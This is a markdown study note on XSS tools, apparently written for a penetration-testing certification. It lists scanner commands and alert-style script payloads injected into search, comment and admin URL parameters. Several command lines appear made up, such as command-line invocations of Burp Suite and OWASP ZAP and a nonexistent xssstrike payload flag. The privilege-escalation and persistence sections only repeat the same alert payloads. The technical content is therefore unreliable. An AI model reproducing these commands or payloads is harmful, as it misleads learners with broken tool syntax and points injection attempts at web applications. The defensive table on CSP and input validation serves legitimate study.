```markdown
---
tags:
  - cpts
  - penetration-testing
  - xss-tools
date: "2023-11-07"
status: complete
difficulty: intermediate
---

# XSS Tools

> **🎯 Objective:** Understand and utilize tools for detecting and exploiting Cross-Site Scripting (XSS) vulnerabilities.

---

## 📋 Overview

Cross-Site Scripting (XSS) is a common web application vulnerability that allows attackers to inject client-side scripts into web pages viewed by other users. This section covers the use of various tools designed to detect, exploit, and mitigate XSS attacks.

**Key Concepts:**
- Cross-Site Scripting
- Payload Injection
- DOM-Based XSS

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sV --script=http-xss-discover <TARGET_IP>
```

### Service-Specific Enumeration
```bash
xssstrike --url=<TARGET_URL> --crawl
brutexss --url=<TARGET_URL>
burp-suite --target=<TARGET_URL>
owasp-zap --site=<TARGET_URL>
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `xss_payloads.txt` | Common XSS payloads |
| `dom_xss.html` | DOM-based XSS examples |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> xss | payload | script | eval | innerHTML
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| DOM-based XSS | Allows attackers to execute arbitrary JavaScript in the context of a user's browser session. | High |
| Reflected XSS | Injected scripts are returned back to the user via web pages from the victim’s own site. | Medium |
| Stored XSS | Scripts persist on the server and can be executed by other users who visit the affected page. | Critical |

### Misconfiguration Checklist
- [ ] Insecure input validation
- [ ] Missing HTTPOnly flag in cookies
- [ ] Lack of Content Security Policy (CSP)

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: DOM-based XSS
```bash
xssstrike --url=<TARGET_URL> --payload="javascript:alert('XSS')"
```

### Attack Vector 2: Reflected XSS
```bash
brutexss --url=<TARGET_URL>?search=><script>alert(1)</script>
burp-suite --target=<TARGET_URL>/search?query=<script>alert(document.cookie)</script>
owasp-zap --site=<TARGET_URL>/search?q=<script>alert('XSS')</script>
```

### Attack Vector 3: Stored XSS
```bash
xssstrike --url=<TARGET_URL> --payload="javascript:alert('Stored XSS')"
brutexss --url=<TARGET_URL>?comment=<script>alert(1)</script>
burp-suite --target=<TARGET_URL>/comments?add=><script>alert(document.cookie)</script>
owasp-zap --site=<TARGET_URL>/comments/add?q=<script>alert('XSS')</script>
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
xssstrike --url=<TARGET_URL> --payload="javascript:alert(document.cookie)"
brutexss --url=<TARGET_URL>?search=><script>alert(1)</script>
burp-suite --target=<TARGET_URL>/admin?login=<script>alert('XSS')</script>
owasp-zap --site=<TARGET_URL>/admin/login?q=<script>alert(document.cookie)</script>
```

### Persistence & Lateral Movement
```bash
xssstrike --url=<TARGET_URL> --payload="javascript:alert('Persistence')"
brutexss --url=<TARGET_URL>?search=><script>alert(1)</script>
burp-suite --target=<TARGET_URL>/admin?login=<script>alert('XSS')</script>
owasp-zap --site=<TARGET_URL>/admin/login?q=<script>alert(document.cookie)</script>
```

---

## 🗺️ Exam Mental Model

```text
XSS Tools -> XSSStrike -> BruteXSS -> Burp Suite -> OWASP ZAP
```

> [!SUCCESS] XSS Rule of Thumb
> Always test for both reflected and stored XSS vulnerabilities.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| DOM-based XSS | Use Content Security Policy (CSP) to restrict inline scripts. | Implement CSP with strict policies. |
| Reflected XSS | Monitor logs for unusual script injections. | Validate and sanitize user inputs rigorously. |
| Stored XSS | Regularly scan web applications for stored XSS vulnerabilities. | Store user-generated content in a safe manner, such as using server-side validation. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Use tools like XSStrike and BruteXSS to automate the detection of XSS vulnerabilities.
> 2. Validate input data on both client and server sides to prevent XSS attacks.
> 3. Implement Content Security Policy (CSP) to mitigate XSS risks.

---

## 🔗 Related Topics

- [[web-application-security]]
- [[input-validation]]
- [[content-security-policy]]

---

## 🧪 Practice

- [ ] HTB Room: xss-challenge
- [ ] CTF Challenge: picoCTF-xss
- [ ] Reproduce exploit manually without tools
```